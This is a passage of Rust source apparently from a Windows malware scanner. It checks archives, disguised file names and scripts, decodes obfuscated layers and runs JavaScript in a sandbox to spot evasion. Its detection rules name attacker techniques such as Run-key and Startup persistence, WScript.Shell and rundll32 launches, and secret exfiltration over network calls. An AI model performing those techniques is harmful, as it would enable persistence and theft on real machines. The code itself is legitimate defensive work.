/// What has come out of one archive.
#[derive(Default)]
struct Contents<'a> {
    /// Where it is: "outer.zip > ".
    prefix: &'a str,
    depth: usize,
    files: usize,
    /// And whether it is a script, which rarely travels alone for a good reason.
    hits: Vec<(Finding, bool)>,
    locked: Vec<String>,
    unread: Vec<String>,
    /// Its own structure could not be read, so nothing in it was checked.
    broken: bool,
    /// Archives in it, to open next: (copy, name).
    archives: Vec<(PathBuf, String)>,
}

impl Contents<'_> {
    fn lock(&mut self, name: &str) {
        self.locked.extend(What::of(name).runs.then(|| format!("inside: {name}")));
    }

    /// A program too big to unpack. Real ones hardly shrink; one that nearly vanishes is empty space around something small.
    fn inflated(&mut self, name: &str, size: u64, packed: u64) {
        if What::of(name).runs && size > MAX_ENTRY as u64 && size / 50 > packed {
            let mut f = Finding { inside: format!("{}{name}", self.prefix), ..Finding::default() };
            f.add(3, "blown up with empty space to dodge scanners", "T1027.001");
            self.hits.push((f, false));
        }
    }

    fn miss(&mut self, name: &str) {
        self.unread.extend(What::of(name).runs.then(|| format!("inside: {name}")));
    }
}

/// What a file in an archive is, going by its name.
struct What {
    name: String,
    /// Starts something on a double-click. Web pages do too, but are sent around for good reasons.
    runs: bool,
    script: bool,
    lure: bool,
    archive: bool,
    document: bool,
    code: bool,
}

impl What {
    fn of(full_name: &str) -> What {
        // Windows drops dots and spaces at the end of a name when it unpacks.
        let name = full_name.rsplit('\\').next().unwrap_or("").trim_end_matches(['.', ' ']);
        let ext = name.rsplit_once('.').map_or(String::new(), |(_, e)| e.to_ascii_lowercase());
        let code = [PROGRAM_EXTS, RUNNABLE_EXTS, SCRIPT_EXTS].iter().any(|e| e.contains(&ext.as_str()));
        What {
            name: name.to_string(),
            runs: code && !matches!(ext.as_str(), "html" | "htm" | "svg"),
            script: SCRIPT_EXTS.contains(&ext.as_str()) || ext == "lnk",
            lure: LURE_EXTS.contains(&ext.as_str()),
            archive: is_archive(name),
            document: is_document(name),
            code,
        }
    }

    fn known(&self) -> bool {
        self.code || self.lure || self.archive || self.document
    }
}

/// Windows' error when an antivirus refuses access to a file.
fn is_infected(e: &std::io::Error) -> bool {
    matches!(e.raw_os_error(), Some(225 | 226))
}

const DISGUISED: &str = "[decoded] disguises what it does";
const KNOWN: &str = "on your list of known malware";
/// Not fangscan's own finding: Windows refused to read or keep the file because the antivirus objected.
const BLOCKED: &str = "[antivirus] your antivirus (not fangscan) blocked this file as malware";

fn scan_file(path: &Path, sandbox: bool, bytes: &AtomicU64) -> Option<Finding> {
    scan_as(path, None, &path.file_name()?.to_string_lossy(), sandbox, bytes)
}

/// Checks a file called `file_name`: the one at `path`, or `data`, which is only written to `path` if something else has
/// to read it.
fn scan_as(path: &Path, data: Option<&[u8]>, file_name: &str, sandbox: bool, bytes: &AtomicU64) -> Option<Finding> {
    let name = file_name.to_lowercase();
    let parts: Vec<&str> = name.split('.').collect();
    let ext = if parts.len() > 1 { parts[parts.len() - 1] } else { "" };
    let prev = if parts.len() > 2 { parts[parts.len() - 2] } else { "" };

    // Only scripts are read whole; for anything else the header is all the rules look at.
    let limit = if SCRIPT_EXTS.contains(&ext) { MAX_READ } else { HEADER };
    let mut buf = Vec::new();
    let mut f = Finding { path: path.to_path_buf(), ..Finding::default() };
    let mut size = data.map(|d| d.len() as u64).unwrap_or(0);
    if let Some(d) = data {
        buf.extend_from_slice(&d[..d.len().min(limit as usize)]);
    } else {
        match fs::File::open(path) {
            Ok(file) => {
                match file.metadata() {
                    Ok(meta) => size = meta.len(),
                    Err(e) => f.unchecked.push(format!("could not be read: metadata failed: {e}")),
                }
                if let Err(e) = file.take(limit).read_to_end(&mut buf) {
                    // Its name can still be judged, which needs no contents.
                    buf.clear();
                    if is_infected(&e) {
                        f.add(5, BLOCKED, "");
                    }
                    f.unchecked.push(format!("could not be read: {e}"));
                }
            }
            Err(e) => {
                if is_infected(&e) {
                    f.add(5, BLOCKED, "");
                }
                f.unchecked.push(format!("could not be read: {e}"));
            }
        }
    }
    // Writes `data` out. False if the antivirus objected, or took the file away right after.
    let allowed = || match data.map(|d| fs::write(path, d)) {
        None => true,
        Some(Ok(())) => path.exists(),
        Some(Err(e)) => !is_infected(&e),
    };
    bytes.fetch_add(buf.len() as u64, Relaxed);
    if limit == MAX_READ && size > MAX_READ {
        f.unchecked.push(format!("only partly checked: scripts are read up to {} MB", MAX_READ >> 20));
    }
    let supported = SCRIPT_EXTS.contains(&ext)
        || PROGRAM_EXTS.contains(&ext)
        || RUNNABLE_EXTS.contains(&ext)
        || is_program(&buf)
        || is_archive(file_name)
        || is_document(file_name);
    let plain = ["txt", "csv"].contains(&ext);
    if !supported && !plain {
        f.unchecked
            .push(format!("unsupported: no content inspection is implemented for {} files", if ext.is_empty() { "such".into() } else { format!(".{ext}") }));
    } else if !supported && size > buf.len() as u64 {
        f.unchecked.push(format!("unsupported: .{ext} files are only looked at as far as their first {HEADER} bytes"));
    }

    let web = WEB_EXTS.contains(&ext);
    // JavaScript the sandbox can judge by what it does.
    let js = sandbox && JS_EXTS.contains(&ext);
    let hiding = |t: &str| t.starts_with("T1027") || t == "T1140";
    // Overlapping rules share a meaning: count each meaning once, at its highest weight. Every big web bundle has light
    // signs, so there they count at most twice, hiding (long lines, eval, base64...) once: alone they never add up to a verdict.
    let add = |f: &mut Finding, weight: u32, why: String, technique: &'static str| {
        let enough = |f: &Finding| f.reasons.iter().filter(|r| r.0 == 1).count() >= 2 || hiding(technique) && f.reasons.iter().any(|r| r.0 > 0 && hiding(r.2));
        let weight = if web && weight == 1 && enough(f) { 0 } else { weight };
        match f.reasons.iter_mut().find(|(_, r, _)| r.ends_with(why.trim_start_matches("[sandbox] ").trim_start_matches("[decoded] "))) {
            Some(known) if known.0 < weight => *known = (weight, why, technique),
            Some(_) => {}
            None => f.reasons.push((weight, why, technique)),
        }
    };

    if known_bad(path, data, ext, is_program(&buf)) {
        add(&mut f, 10, KNOWN.into(), "");
    }
    // Whatever it is called: malware drops programs as .dat or .tmp too. One from an archive is only written to disk
    // when Windows has a signature to verify on it.
    let program = is_program(&buf);
    let mut read = buf.len() as u64;
    let in_memory = if program { data.and_then(program::examine_unsigned) } else { None };
    if program && in_memory.is_none() && !allowed() {
        add(&mut f, 5, BLOCKED.into(), "");
    } else if program {
        let seen = in_memory.unwrap_or_else(|| program::examine(path));
        bytes.fetch_add(seen.read, Relaxed);
        for (weight, why, technique) in seen.reasons {
            add(&mut f, weight, why, technique);
        }
        seen.texts.iter().for_each(|text| indicators(text, &mut f.indicators));
        f.evidence = seen.evidence;
        read = read.max(seen.read);
        f.unchecked.extend(seen.unchecked);
    }
    // Last, as a program is read further by its own checks. Those say so themselves when they stop early.
    if supported && limit == HEADER && size > read && f.unchecked.is_empty() && !is_archive(file_name) && !is_document(file_name) {
        f.unchecked.push(format!("only partly checked: content inspection read {read} of {size} bytes"));
    }
    if name.contains('\u{202e}') {
        add(&mut f, 5, "right-to-left override character hides the real extension".into(), "T1036.002");
    }
    // Windows and Office themselves name their "recent files" shortcuts photo.png.lnk.
    let folder = path.parent().map_or(String::new(), |p| p.to_string_lossy().to_lowercase());
    let recent = ext == "lnk" && (folder.ends_with("\\windows\\recent") || folder.ends_with("\\office\\recent"));
    if LURE_EXTS.contains(&prev) && RUNNABLE_EXTS.contains(&ext) && !recent {
        add(&mut f, 4, format!("double extension .{prev}.{ext}"), "T1036.007");
    }
    if LURE_EXTS.contains(&ext) && is_program(&buf) {
        add(&mut f, 5, format!("program disguised as .{ext}"), "T1036.008");
    }

    let mut scripted = None; // where the reasons about its contents start
    if SCRIPT_EXTS.contains(&ext) && !is_own_report(&buf) {
        // Collapse "\\" so registry paths match whether written in a JS string or plain text.
        let source = strip_images(&decode(&buf));
        let text = source.to_ascii_lowercase().replace("\\\\", "\\");
        scripted = Some(f.reasons.len());
        let mut strong = false;
        for &(pattern, weight, why, technique) in rules() {
            if text.contains(pattern) {
                strong |= weight >= 3;
                let weight = match weight {
                    _ if only_reads(&text, pattern) => 0,
                    // In web code a telling word is only a mention, until the sandbox sees the script do it. An editor
                    // knows the names of all commands, and a web page has no sandbox.
                    2.. if js => u32::from(!(pattern == "rundll32" && opens_links(&text))),
                    2 if web => 1,
                    // PowerShell scripts name their own language in comments and checks.
                    2 if pattern == "powershell" && matches!(ext, "ps1" | "psm1") => u32::from(starts_powershell(&text)),
                    _ => weight,
                };
                add(&mut f, weight, why.into(), technique);
            }
        }
        for &(words, weight, why, technique) in &local::lists().rules {
            if words.split('&').all(|w| text.contains(w)) {
                add(&mut f, weight, why.into(), technique);
            }
        }
        if text.lines().any(|l| l.len() > 5000) {
            add(&mut f, 1, "very long line (packed/obfuscated)".into(), "T1027");
        }
        let e = entropy(source.as_bytes());
        if source.len() > 1024 && e > 5.6 {
            add(&mut f, 1, format!("high entropy, {e:.1} bits/byte (encoded payload)"), "T1027");
        }
        indicators(&source, &mut f.indicators);
        if text.contains("#@~^") {
            add(&mut f, 3, "encoded with Microsoft's script encoder".into(), "T1027");
        }

        let lang = if POWERSHELL_EXTS.contains(&ext) { Some(Lang::PowerShell) } else { VBSCRIPT_EXTS.contains(&ext).then_some(Lang::VbScript) };
        if let Some(lang) = lang {
            // cmd.exe ignores carets: pow^ers^hell
            let readable = if matches!(ext, "bat" | "cmd") { source.replace('^', "") } else { source };
            let telling = |t: &str| {
                let low = t.to_ascii_lowercase();
                rules().iter().any(|r| r.1 >= 2 && low.contains(r.0))
            };
            let found = unhide(&readable, lang, &telling);
            for hidden in &found.programs {
                add(&mut f, 5, "[decoded] carries a hidden program".into(), "T1027.009");
                let mut seen = program::Seen::default();
                program::contents(hidden, "[decoded] ", 1, &mut seen);
                for (weight, why, technique) in seen.reasons {
                    add(&mut f, weight, why, technique);
                }
                f.evidence.extend(seen.evidence);
            }
            let mut hid = false;
            for layer in &found.layers {
                let low = layer.to_ascii_lowercase();
                indicators(layer, &mut f.indicators);
                for rule in rules() {
                    let Some(at) = low.find(rule.0).filter(|_| !text.contains(rule.0)) else { continue }; // judged already
                    // "iex" in the open is spelled out by unhide, so that alone is not hiding.
                    let hidden = !(rule.0 == "invoke-expression" && text.contains("iex"));
                    if hidden && rule.1 >= 2 {
                        hid = true;
                        let line_start = layer[..at].rfind('\n').map_or(0, |n| n + 1);
                        let line = layer[line_start..].lines().next().unwrap_or("").trim_end();
                        let shown = format!("decoded: {}", snippet(line, at - line_start));
                        if f.evidence.len() < 8 && !f.evidence.contains(&shown) {
                            f.evidence.push(shown);
                        }
                    }
                    add(&mut f, rule.1, format!("[decoded] {}", rule.2), rule.3);
                }
            }
            if hid {
                add(&mut f, 2, DISGUISED.into(), "T1027");
            }
        }

        // Only JS that hides something, mentions something odd or talks to Windows gets the sandbox.
        let odd = strong
            || text.contains("child_process")
            || f.reasons.iter().any(|r| hiding(r.2) || r.1 == ANTI_VM)
            || f.reasons.iter().map(|r| r.0).sum::<u32>() >= 2;
        // Reading cookies and reaching the network is enough to check whether the one goes out through the other.
        let reads_secrets = SECRETS.iter().any(|p| text.contains(p));
        let talks = ["fetch(", "sendbeacon", "new image", "xmlhttprequest", "websocket", "('http", "(\"http", "axios"].iter().any(|p| text.contains(p));
        let wants_run = odd || reads_secrets && talks || WINDOWS_API.iter().any(|p| text.contains(p));
        if wants_run && !sandbox && JS_EXTS.contains(&ext) {
            f.unchecked.push("JavaScript sandbox not available (Java is missing, or the sandbox was not built from the current source): this script was only checked statically".into());
        }
        if js && wants_run {
            if !allowed() {
                add(&mut f, 5, BLOCKED.into(), "");
            }
            let clear = strong || f.reasons.iter().any(|r| r.0 >= 2);
            let mut judged = false;
            let mut converted = None;
            // Why a script the sandbox can't read was not rewritten either: the report says so.
            let mut why = String::new();
            let runs = detonate(path, file_name, "pc").and_then(|mut trace| {
                // Modern JavaScript: rewrite it once in the kind the sandbox engine reads, and run that instead.
                // The engine reads x?.[0] but stumbles over it when x is missing, so a script that stopped there is rewritten too.
                let stopped = || text.contains("?.") && trace.contains("\nerror: ") && Run::read(&trace).acts().next().is_none();
                let newer = trace.contains("\nunreadable: ") || stopped();
                if newer && text.len() > MAX_CONVERT {
                    why = format!(", over {} KB, too large to rewrite", MAX_CONVERT >> 10);
                } else if newer && !clear && BIG_SCAN.load(Relaxed) {
                    why = ", not rewritten in a scan this big; scan the file alone to see it".into();
                } else if newer {
                    match detonate(path, file_name, "convert") {
                        Ok(code) => converted = Scratch::new(&code),
                        Err(e) => why = format!(", {e}"),
                    }
                    if let Some(copy) = &converted {
                        trace = detonate(&copy.0, file_name, "pc")?;
                    }
                }
                let path = converted.as_ref().map_or(path, |copy| &copy.0);
                let first = Run::read(&trace);
                // What it saw stands, even if a later run can't start: then there is nothing to add to it or to compare it with.
                let mut again =
                    |profile: &str| detonate(path, file_name, profile).map_err(|e| f.unchecked.push(format!("JavaScript sandbox failed: {e}"))).ok();
                // Hiding means acting on the real PC only, so a script that did nothing there needs no VM run.
                let vm = if first.acts().next().is_none() { Run::default() } else { Run::read(again("vm").as_ref().unwrap_or(&trace)) };
                // It looked for a build server, and some scripts only steal from those, whatever they do elsewhere.
                if trace.contains("\nread: process.env.") {
                    trace += &again("pc+ci").unwrap_or_default(); // added, so that a first run cut short is still told
                }
                indicators(&trace, &mut f.indicators);
                let mut pc = Run::read(&trace);
                pc.unreadable |= newer && converted.is_none();
                Ok((first, vm, pc))
            });
            match runs {
                Ok((first, vm, pc)) => {
                    let path = converted.as_ref().map_or(path, |copy| &copy.0);
                    if pc.unreadable {
                        add(&mut f, 0, format!("[sandbox] could not run it: newer or broken JavaScript{why}"), "");
                        f.unchecked.push(format!("JavaScript the sandbox could not run (newer or broken syntax{why}): static checks only"));
                    }
                    if pc.stopped {
                        f.unchecked.push("the script stopped on an error in the JavaScript sandbox, so its behaviour was only partly seen".into());
                    }
                    if pc.unseen {
                        f.unchecked.push("the script ran code the sandbox could not see, such as a download, so its behaviour was only partly seen".into());
                    }
                    if let Some(why) = &pc.unavailable {
                        add(&mut f, 0, format!("[sandbox] not run: {why}"), "");
                        f.unchecked.push(format!("JavaScript sandbox unavailable: {why}"));
                    }
                    for run in [&pc, &vm] {
                        if run.crashed {
                            f.unchecked.push(
                                "the JavaScript sandbox reached a limit or crashed before the script finished, so its behaviour was only partly seen".into(),
                            );
                        }
                        if run.timed_out {
                            f.unchecked.push("the JavaScript sandbox timed out (20 s), so its behaviour was only partly seen".into());
                        }
                    }
                    if pc.probed_java || vm.probed_java {
                        add(&mut f, 0, "[sandbox] reached for Java, which the sandbox does not have (blocked)".into(), "");
                    }
                    if pc.refused || vm.refused {
                        // Getting past Rhino's own lockdown is no accident: that is an attack on the sandbox.
                        add(&mut f, 5, ESCAPE.into(), "");
                    }
                    f.unchecked.dedup();
                    judged = !pc.unreadable && pc.unavailable.is_none();
                    f.network = pc.network.clone();
                    f.touched = pc.touched.clone();
                    let hits = || vm.hits.iter().chain(&pc.hits);
                    let only_made = only_reads(&text, SHELL) && !vm.calls && !pc.calls;
                    for (rule, _, _) in hits().filter(|h| !(only_made && h.0.0 == SHELL)) {
                        add(&mut f, rule.1, format!("[sandbox] {}", rule.2), rule.3);
                    }
                    // The run explained the only place that names the program, so the word itself is no sign any more.
                    for rule in pc.asked.iter().filter(|r| text.matches(r.0).count() == 1 && !hits().any(|h| h.0.0 == r.0)) {
                        f.reasons.iter_mut().filter(|r| r.1 == rule.2).for_each(|r| r.0 = 0);
                    }
                    for line in vm.shown.iter().chain(&pc.shown) {
                        if f.evidence.len() < 8 && !f.evidence.contains(line) {
                            f.evidence.push(line.clone());
                        }
                    }
                    let hidden = first.hidden_from(&vm); // an analysis machine is no build server, so that run says nothing here
                    if !hidden.is_empty() {
                        add(&mut f, 5, EVASIVE.into(), "T1497");
                        let mut lines: Vec<&str> = Vec::new();
                        for (_, line) in &hidden {
                            if lines.len() < 4 && !lines.contains(line) {
                                lines.push(line);
                            }
                        }
                        f.evidence.splice(0..0, lines.iter().map(|line| format!("real PC only: {line}")));
                        // Eleven more JVMs per file: in a scan of thousands of files, that is left for a scan of the file itself.
                        if BIG_SCAN.load(Relaxed) {
                            f.triggers = vec![NOT_LOOKED_FOR];
                            f.unchecked.push("partially scanned: detailed evasion-trigger profiling is skipped in large scans".into());
                        } else {
                            f.triggers = find_triggers(path, file_name, &hidden);
                        }
                    }
                    f.chain = pc.chain();
                }
                Err(e) => {
                    add(&mut f, 0, format!("[sandbox] {e}"), "");
                    f.unchecked.push(format!("JavaScript sandbox failed: {e}"));
                }
            }
            // Nobody saw what it does. In a big app the words mean nothing, in a small script they deserve a look.
            if !judged && strong && text.len() <= SMALL {
                add(&mut f, 2, "mentions tools that malware uses, and could not be run to check".into(), "");
            }
        }
    }

    // Whoever signed a script can be held to account for it, as with programs: weak signs don't count, strong ones in
    // full, and every finding stays in the report. Its name is judged as before.
    if let Some(base) = scripted.filter(|&b| f.reasons[b..].iter().map(|r| r.0).sum::<u32>() > 0) {
        if f.reasons.iter().map(|r| r.0).sum::<u32>() >= SUSPICIOUS && allowed() && program::script_signature(path, &buf).trusted() {
            program::discount(&mut f.reasons[base..]);
            f.reasons.push((0, "signed by a publisher Windows trusts (checked offline)".into(), ""));
        }
    }

    if f.indicators.iter().any(|address| local::lists().is_bad_address(address)) {
        add(&mut f, 10, "contacts an address on your list of bad ones".into(), "");
    }
    f.score = f.reasons.iter().map(|r| r.0).sum();
    Some(f)
}

/// Whether a PowerShell script starts another PowerShell, rather than only naming its own language.
fn starts_powershell(text: &str) -> bool {
    let quotes = ['"', '\''];
    text.match_indices("powershell").any(|(at, word)| {
        let (before, after) = (&text[..at], &text[at + word.len()..]);
        after.starts_with(".exe")
            || after.trim_start_matches(quotes).trim_start().starts_with(['-', '/', '$', '&', '{', '(', '"', '\'', '`'])
            || before.ends_with(quotes) && after.starts_with(quotes)
            || ["&", "|", "start", "start-process", "-filepath"].iter().any(|w| before.trim_end_matches(quotes).trim_end().ends_with(w))
    })
}

/// Whether a script names rundll32 only for the usual way to open a link. What it opens is for the sandbox to see.
fn opens_links(text: &str) -> bool {
    text.split("rundll32").skip(1).all(|after| {
        let args: String = after.chars().filter(|c| !c.is_whitespace() && !matches!(c, '"' | '\'' | '[' | ',')).take(40).collect();
        args.strip_prefix(".exe").unwrap_or(&args).starts_with("url.dllfileprotocolhandler")
    })
}

const SHELL: &str = "wscript.shell";

/// Whether a script with a shell object in hand may use it to run something or to start with Windows. Anything called
/// without spelling out its name counts too: the text can't tell what that does.
fn calls_something(text: &str) -> bool {
    let text: String = text.chars().filter(|c| !matches!(c, '^' | '`')).collect(); // escapes that cmd and PowerShell ignore
    // What stands before and after each place where `name` is a word of its own.
    let uses = |name: &str| -> Vec<(&str, &str)> {
        let part = |c: char| c.is_alphanumeric() || c == '_';
        let around = text.match_indices(name).map(|(at, _)| (&text[..at], &text[at + name.len()..]));
        around.filter(|(before, after)| !before.ends_with(part) && !after.starts_with(part)).collect()
    };
    let space = |c: char| c.is_whitespace() || matches!(c, '_' | '['); // VBScript: "_" continues a line, x.[Run] is x.Run
    let member = |name: &&str| {
        let of = [".", "%", "foreach", "foreach-object"];
        uses(name).iter().any(|(before, _)| of.iter().any(|o| before.trim_end_matches(space).ends_with(o)))
    };
    // VBScript's Execute is a statement; in "repairs to execute" and "# execute it" it is only a word.
    let statement = |name: &&str| {
        uses(name).iter().any(|(before, _)| {
            let line = before.rsplit(['\n', '\r']).next().unwrap_or("").trim_end();
            ["then", "else"].iter().any(|w| line.ends_with(w)) || !line.ends_with(|c: char| c.is_alphanumeric() || matches!(c, '#' | '\'' | '.' | ','))
        })
    };
    let packed: String = text.chars().filter(|c| !c.is_whitespace()).collect();
    // x."name"( and x.$name(
    let quoted = packed.match_indices(['"', '\'']).any(|(at, quote)| {
        packed[..at].ends_with('.') && packed[at + 1..].split_once(quote).is_some_and(|(name, after)| name.len() < 80 && after.starts_with('('))
    });
    let variable =
        packed.split(".$").skip(1).any(|after| after.trim_start_matches(|c: char| c.is_alphanumeric() || matches!(c, '_' | ':' | '{' | '}')).starts_with('('));
    // | % $name, | ForEach-Object -MemberName $name
    let piped = ["|%", "|foreach", "|foreach-object"]
        .iter()
        .any(|p| packed.split(p).skip(1).any(|after| after.starts_with(['$', '(', '"', '\'']) || after.starts_with("-m")));
    // A special folder that isn't named outright may be the Startup folder.
    let folders = packed.replace("specialfolders.item(", "specialfolders(");
    let unknown_folder = folders.split("specialfolders(").skip(1).any(|arg| {
        let name = arg.strip_prefix(['"', '\'']).and_then(|a| a.split_once(['"', '\'']));
        !name.is_some_and(|(_, after)| after.starts_with(')'))
    });
    let startup = ["\\startup", "startup\"", "startup'", "startup)", "shell:startup"];
    let unnamed = [".(", "[\"", "['", "](", ".invoke", "invokemember", "invoke-expression", "scriptblock]", "fromcharcode", "newfunction", "callbyname"];
    ["run", "exec", "regwrite", "sendkeys"].iter().any(|name| member(name))
        || ["execute", "executeglobal"].iter().any(|name| statement(name))
        || ["eval", "iex"].iter().any(|name| !uses(name).is_empty())
        || quoted
        || variable
        || piped
        || unknown_folder
        || startup.iter().chain(&unnamed).any(|w| packed.contains(w))
}

/// Whether a script that names something malware uses only does the harmless part: looks at what starts with Windows,
/// as support tools do, or has WScript.Shell make a shortcut or show a message.
fn only_reads(text: &str, pattern: &str) -> bool {
    let any = |words: &[&str]| words.iter().any(|w| text.contains(w));
    match pattern {
        SHELL => !calls_something(text),
        "schtasks" => any(&["/query"]) && !any(&["/create", "/change", "/run", "/delete"]),
        "currentversion\\run" => {
            any(&["reg query", "reg.exe query", "get-itemproperty", "regread"])
                && !any(&[" add ", " import ", "regedit", "new-item", "set-item", "regwrite", "setvalue", "stringvalue", "\nsp ", ";sp ", "; sp "])
        }
        _ => false,
    }
}

/// One sandbox run as the rules see it.
#[derive(Default)]
struct Run {
    /// Every rule match in order: (rule, the line around the match, whether that line is decoded code).
    hits: Vec<(&'static Rule, String, bool)>,
    /// Lines worth showing as evidence.
    shown: Vec<String>,
    network: Vec<String>,
    touched: Vec<&'static str>,
    unreadable: bool,
    /// JsBox refused to run the sample: why.
    unavailable: Option<String>,
    timed_out: bool,
    /// The run was cut short: too many instructions, stuck, a memory or CPU limit, a crash, or it never started.
    crashed: bool,
    /// The script asked for Rhino's Java globals, which the sandbox hides.
    probed_java: bool,
    /// Java's SecurityManager stopped something, so the script got past Rhino's lockdown.
    refused: bool,
    /// The script's own code ended with an error, before its last line.
    stopped: bool,
    /// It ran code that only the sandbox made up, such as an answer from the network.
    unseen: bool,
    /// Programs it started only with what its caller gave it: see Spy.asked in JsBox.
    asked: Vec<&'static Rule>,
    /// It did something a shell object can do harm with: see calls_something. Judged on whole lines, as `hits` are cut short.
    calls: bool,
}

impl Run {
    /// Reads JsBox's trace. The format, line by line, is documented in docs/ARCHITECTURE.md.
    fn read(trace: &str) -> Run {
        let mut run = Run::default();
        for line in trace.lines() {
            let low = line.to_ascii_lowercase(); // same byte offsets as `line`
            let code = ["eval:", "new function:", "atob:"].iter().any(|p| low.starts_with(p));
            run.unreadable |= line.starts_with("unreadable: ");
            if let Some(why) = line.strip_prefix("unavailable: ") {
                run.unavailable = Some(why.to_string());
            }
            run.stopped |= line.starts_with("stopped: ");
            run.timed_out |= line == TIMED_OUT;
            run.unseen |= line.starts_with("unseen: ");
            run.crashed |= line.starts_with("killed: ") && line != TIMED_OUT;
            run.probed_java |= line.starts_with("blocked: Java access");
            run.refused |= line.starts_with("blocked: security-manager");
            let real = ["call ", "new ", "set "].iter().any(|p| low.starts_with(p));
            run.calls |= real && calls_something(&low);
            for (pattern, what) in TOUCHES {
                if !code && low.contains(pattern) && !run.touched.contains(what) {
                    run.touched.push(what);
                }
            }
            let mut matched = (line.starts_with("killed:") || line.starts_with("exit:")).then_some(0);
            for rule in rules() {
                let Some(at) = low.find(rule.0) else { continue };
                // VM names in runtime values are our own fake machine; only decoded code counts.
                if rule.2 == ANTI_VM && !code {
                    continue;
                }
                // A package's helper that starts a program does that much. What the program then does is up to the caller.
                if low.starts_with("asked ") && rule.2 != STARTS {
                    run.asked.push(rule);
                    continue;
                }
                run.hits.push((rule, snippet(line, at), code));
                matched.get_or_insert(at);
            }
            if let Some(at) = NETWORK.iter().filter(|_| real).find_map(|p| low.find(p)) {
                // Only what goes out counts, not where the data came from: the part after the call's name.
                let secret = SECRETS.iter().any(|p| low[at..].match_indices(p).any(|(s, _)| whole(&low[at + s + p.len()..], p)));
                if secret && (low.contains("://") || low.contains(".send(")) {
                    run.hits.push((STEALS, snippet(line, at), code));
                    matched.get_or_insert(at);
                }
                let shown: String = line.chars().take(400).collect();
                // Using an answer, as in fetch(...).text(), is not another request.
                let again = run.network.iter().any(|n| shown.contains(n.trim_start_matches("call ")));
                if (low.contains("://") || low.contains(".send(")) && run.network.len() < 12 && !again {
                    run.network.push(shown);
                }
            }
            if let Some(shown) = matched.map(|at| snippet(line, at)).filter(|s| !run.shown.contains(s)) {
                run.shown.push(shown);
            }
        }
        run
    }

    /// The dangerous things the script really did: (meaning, line). The sandbox's own markers (long-sleep:) are the
    /// way there, not the deed, and decoded code is logged even by runs that then quit without running it.
    fn acts(&self) -> impl Iterator<Item = (&'static str, &str)> {
        let deed = |r: &Rule, code: bool| r.1 >= 2 && !r.0.ends_with(':') && !code;
        self.hits.iter().filter(move |h| deed(h.0, h.2)).map(|h| (h.0.2, h.1.as_str()))
    }

    fn did(&self, what: &str) -> bool {
        self.acts().any(|(w, _)| w == what)
    }

    /// What this run did that `other` never did. One line each, the longest: Run("powershell ...") says more than
    /// new ActiveXObject(...).
    fn hidden_from(&self, other: &Run) -> Vec<(&'static str, &str)> {
        let mut hidden: Vec<(&'static str, &str)> = Vec::new();
        for (what, line) in self.acts().filter(|(w, _)| !other.did(w)) {
            match hidden.iter_mut().find(|(w, _)| *w == what) {
                Some(slot) if slot.1.len() < line.len() => slot.1 = line,
                Some(_) => {}
                None => hidden.push((what, line)),
            }
        }
        hidden
    }

    /// The attack step by step, in the order it happened, each step with its most telling line.
    fn chain(&self) -> Vec<(&'static str, String)> {
        let mut chain: Vec<(&'static str, String)> = Vec::new();
        for (rule, line, code) in &self.hits {
            // Decoded code only proves hiding; what it does shows up as calls when it runs.
            let step = if *code { "hides its code" } else { TECHNIQUES.iter().find(|t| t.0 == rule.3).map_or("", |t| t.2) };
            match chain.iter_mut().find(|(s, _)| *s == step) {
                _ if step.is_empty() => {}
                Some(slot) if !code && slot.1.len() < line.len() => slot.1 = line.clone(),
                Some(_) => {}
                None => chain.push((step, line.clone())),
            }
        }
        chain
    }
}

/// Whether a secret is sent whole. One setting, such as process.env.API_URL, is how honest programs are set up.
fn whole(after: &str, secret: &str) -> bool {
    secret.ends_with('(') || !after.starts_with(['.', '['])
}

/// A temporary file that is gone once it is no longer needed.
struct Scratch(PathBuf);

impl Scratch {
    fn new(text: &str) -> Option<Scratch> {
        let path = env::temp_dir().join(Scratch::name());
        fs::write(&path, text).ok()?;
        Some(Scratch(path))
    }

    fn name() -> String {
        static COUNT: AtomicUsize = AtomicUsize::new(0);
        format!("fangscan-js-{}-{}", std::process::id(), COUNT.fetch_add(1, Relaxed))
    }
}

impl Drop for Scratch {
    fn drop(&mut self) {
        let _ = fs::remove_file(&self.0);
    }
}

/// A temporary folder that is removed with everything in it once it is no longer needed, also after a panic.
struct TempDir(PathBuf);

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

/// Switches on one sandbox giveaway at a time: if the hidden behaviour stops, that is what the script checks for.
fn find_triggers(path: &Path, file_name: &str, hidden: &[(&'static str, &str)]) -> Vec<&'static str> {
    // At once, each run in its own JVM: one that hangs or crashes can't touch the others.
    let runs: Vec<_> = thread::scope(|s| {
        let threads: Vec<_> = TRAITS.iter().map(|(t, _)| s.spawn(move || detonate(path, file_name, &format!("pc+{t}")))).collect();
        threads.into_iter().map(|t| t.join().unwrap_or_else(|_| Err("sandbox run failed".into()))).collect()
    });
    let stops = |trace: &String| {
        let run = Run::read(trace);
        hidden.iter().any(|(what, _)| !run.did(what))
    };
    let found: Vec<_> = TRAITS.iter().zip(&runs).filter(|(_, run)| run.as_ref().is_ok_and(stops)).map(|(t, _)| t.1).collect();
    if found.is_empty() { vec!["several sandbox signs together"] } else { found }
}

/// Web addresses in `text`, defanged (hxxp, [.]) so no report ever turns one into a live link. At most 10.
fn indicators(text: &str, out: &mut Vec<String>) {
    let low = text.to_ascii_lowercase();
    for (at, _) in low.match_indices(['h', 'w']) {
        let Some(scheme) = ["https://", "http://", "wss://", "ws://"].iter().find(|s| low[at..].starts_with(**s)) else { continue };
        let rest = &text[at + scheme.len()..];
        let end = rest.find(|c: char| c.is_whitespace() || c.is_control() || "\"'`<>()[]{},;|\\".contains(c));
        let url = rest[..end.unwrap_or(rest.len())].trim_end_matches('.');
        let host = url.len() - url.find('/').map_or(0, |slash| url.len() - slash);
        let safe = format!("{}{}{}", scheme.replacen("http", "hxxp", 1), url[..host].replace('.', "[.]"), &url[host..]);
        if !url.is_empty() && out.len() < 10 && !out.contains(&safe) {
            out.push(safe);
        }
    }
}

/// Whether the person named this very file when they started the scan.
fn asked(path: &Path) -> bool {
    ASKED_NOW.load(Relaxed) || ASKED.get().is_some_and(|a| a.iter().any(|a| a == path))
}

/// Whether the file is on the user's own list of malware hashes, %LOCALAPPDATA%\fangscan\known-bad.txt, if there is one.
/// shortcut: files over 128 MB are not hashed, to keep memory low; hash them in pieces if such samples matter.
fn known_bad(path: &Path, data: Option<&[u8]>, ext: &str, program: bool) -> bool {
    let list = &local::lists().bad;
    let checked = program || [PROGRAM_EXTS, RUNNABLE_EXTS, SCRIPT_EXTS, LURE_EXTS].iter().any(|e| e.contains(&ext));
    !list.is_empty()
